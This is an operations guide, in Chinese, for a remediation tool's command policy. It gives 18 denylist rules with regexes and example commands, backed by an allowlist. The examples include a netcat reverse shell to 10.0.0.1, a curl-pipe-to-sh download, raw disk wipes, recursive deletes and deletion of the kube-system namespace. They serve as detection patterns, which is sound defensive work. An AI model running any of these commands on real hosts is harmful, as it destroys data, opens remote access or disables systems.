# 修复命令黑名单说明（运维版）

## 用途与生效范围

本清单用于约束 `apply-fix` 可执行的修复命令，防止误操作或篡改后的计划造成不可逆影响。

- 校验时机：`--confirm` 校验通过后、创建执行器之前，先校验整份修复计划。
- 命中处理：立即抛出 `FixPlanError` 并停止，不执行任何命令、不写 `oplog/`；错误信息只给规则 ID 与原因，不回显完整命令。
- 覆盖范围：原始命令与 `sh -c '...'` / `bash -c '...'` 内层命令逐段检查（最多展开 4 层），大小写不敏感。
- 当前状态：黑名单与白名单默认双控，白名单集合为 `remediations/` 中已定义的完整修复命令。
- 白名单匹配：整条命令必须与白名单项完全一致（`fullmatch`），禁止在已定义命令后拼接额外指令；`CommandPolicy(allowlist=())` 可显式关闭白名单、仅保留黑名单。

## 判定顺序

1. 空命令 → 直接拒绝（`deny-empty-command`）。
2. 命中下列任一黑名单规则 → 拒绝，返回第一条命中的规则 ID 与原因。
3. 命令未与白名单中的完整修复命令一致 → 拒绝（`allowlist-denied`）。
4. 全部通过 → 允许执行。

## 18 条黑名单规则

| # | 规则 ID | 禁止行为 | 典型命令示例 |
| --- | --- | --- | --- |
| 1 | `deny-recursive-remove` | 递归删除 | `rm -rf /var/log`、`rm -r /data` |
| 2 | `deny-disk-format` | 格式化或改写分区表 | `mkfs.ext4 /dev/sdb1`、`fdisk`、`parted`、`wipefs`、`shred` |
| 3 | `deny-raw-disk-write` | 裸设备写入 | `dd if=/dev/zero of=/dev/sda` |
| 4 | `deny-power-control` | 关机或重启主机 | `shutdown -h now`、`reboot`、`halt`、`init 0/6` |
| 5 | `deny-critical-file-overwrite` | 覆写认证、启动或内核参数文件 | `echo bad >> /etc/passwd`、`> /etc/shadow`、`>> /etc/fstab`、`> /boot/`、`> /proc/sys/` |
| 6 | `deny-user-management` | 修改账号与权限配置 | `userdel -r olduser`、`useradd`、`passwd`、`visudo` |
| 7 | `deny-open-permission` | 开放全权限 | `chmod 777 /etc/sudoers`、`chmod -R 0777 /data` |
| 8 | `deny-firewall-flush` | 清空或重置防火墙规则 | `iptables -F`、`ip6tables -X`、`nft -F` |
| 9 | `deny-network-down` | 断开网络链路或删除连接 | `ip link set eth0 down`、`nmcli device disconnect` |
| 10 | `deny-critical-service` | 操作关键基础服务 | `systemctl stop/disable/mask/restart kubelet`（含 sshd、containerd、docker、crio、network、firewalld、etcd、kube-apiserver） |
| 11 | `deny-package-removal` | 卸载或批量升级软件包 | `yum remove kernel`、`apt-get purge`、`dnf upgrade`、`rpm -e` |
| 12 | `deny-force-kill` | 强制终止进程 | `kill -9 1234`、`pkill -KILL`、`killall -9` |
| 13 | `deny-kernel-module-remove` | 卸载内核模块 | `rmmod br_netfilter`、`modprobe -r` |
| 14 | `deny-reverse-shell` | 建立交互式反弹 shell | `nc -e /bin/sh 10.0.0.1 4444`、`bash -i` |
| 15 | `deny-pipe-to-shell` | 下载内容直接交给 shell 执行 | `curl http://example.com/install.sh \| sh` |
| 16 | `deny-k8s-destructive` | 删除集群资源或重置节点 | `kubectl delete namespace kube-system`、`kubeadm reset`、`etcdctl del` |
| 17 | `deny-mount-change` | 变更挂载与交换分区 | `mount`、`umount /data`、`swapoff` |
| 18 | `deny-selinux-disable` | 关闭 SELinux 强制模式 | `setenforce 0` |

第 19 类：`deny-empty-command`，拒绝空白或空字符串命令。

## 规则正则对照

规则按列表顺序匹配，具体规则（如第 5 条文件覆写）排在宽泛规则（如第 6 条账号命令）之前，以保证拒绝原因准确。正则使用 `re.IGNORECASE`，与源码 `src/remediations/command_policy.py` 中的 `DEFAULT_DENYLIST` 一致。

```text
deny-recursive-remove        \brm\s+-[a-zA-Z]*[rR][a-zA-Z]*\b
deny-disk-format             \b(?:mkfs(?:\.\w+)?|wipefs|fdisk|parted|shred)\b
deny-raw-disk-write          \bdd\s+if=
deny-power-control           \b(?:shutdown|reboot|halt|poweroff|init\s+[06])\b
deny-critical-file-overwrite (?:>{1,2})\s*(?:/etc/(?:passwd|shadow|fstab|sudoers|ssh/)|/boot/|/proc/sys/)
deny-user-management         \b(?:useradd|userdel|usermod|groupadd|groupdel|passwd|visudo)\b
deny-open-permission         \bchmod\s+(?:-R\s+)?0?777\b
deny-firewall-flush          \b(?:iptables|ip6tables|nft)\s+-[FXZ]\b
deny-network-down            \b(?:ip\s+link\s+set|nmcli\s+(?:device\s+disconnect|connection\s+delete))\b
deny-critical-service        \bsystemctl\s+(?:stop|disable|mask|restart)\s+(?:sshd?|kubelet|containerd|docker|crio|network|NetworkManager|firewalld|etcd|kube-apiserver)\b
deny-package-removal         \b(?:apt-get|apt|yum|dnf|rpm)\s+(?:remove|purge|erase|autoremove|upgrade|dist-upgrade)\b
deny-force-kill              \b(?:kill|pkill|killall)\s+-(?:9|KILL|SIGKILL)\b
deny-kernel-module-remove    \b(?:rmmod|modprobe\s+-r)\b
deny-reverse-shell           \b(?:nc|ncat|netcat)\b[^\n]*\s-e\b|\bbash\s+-i\b
deny-pipe-to-shell           \b(?:curl|wget)\b[^\n|]*\|\s*(?:sh|bash)\b
deny-k8s-destructive         \b(?:kubectl|oc)\s+delete\b|\bkubeadm\s+reset\b|\betcdctl\s+del\b
deny-mount-change            \b(?:mount|umount|swapoff)\b
deny-selinux-disable         \bsetenforce\s+0\b
```

## 运维须知

- **误伤判定**：现有 5 条 sysctl 修复命令（含 `cp -a` 备份原文件、`sed -i` 清理旧配置、`>> /etc/sysctl.d/99-devops-agent.conf` 持久化）均不在拦截范围内，正常修复不受影响。
- **误报处理**：若合法修复动作被拦，先核对 `FixPlanError` 中的规则 ID 与命令内容；需要调整规则时联系开发侧变更 `DEFAULT_DENYLIST`，不要放宽命令计划以绕过校验。
- **为什么不只看黑名单**：黑名单基于命令文本正则，无法覆盖变量拼接、编码等全部绕过方式；默认同时启用白名单双控，只允许 `remediations/` 中已定义的完整修复命令执行。
- **配置位置**：规则定义在当前版本为代码常量 `DEFAULT_DENYLIST` 与 `DEFAULT_ALLOWLIST`，暂不支持外部配置文件；如需按现场环境增删规则，可通过 `CommandPolicy(denylist=..., allowlist=...)` 构造注入。
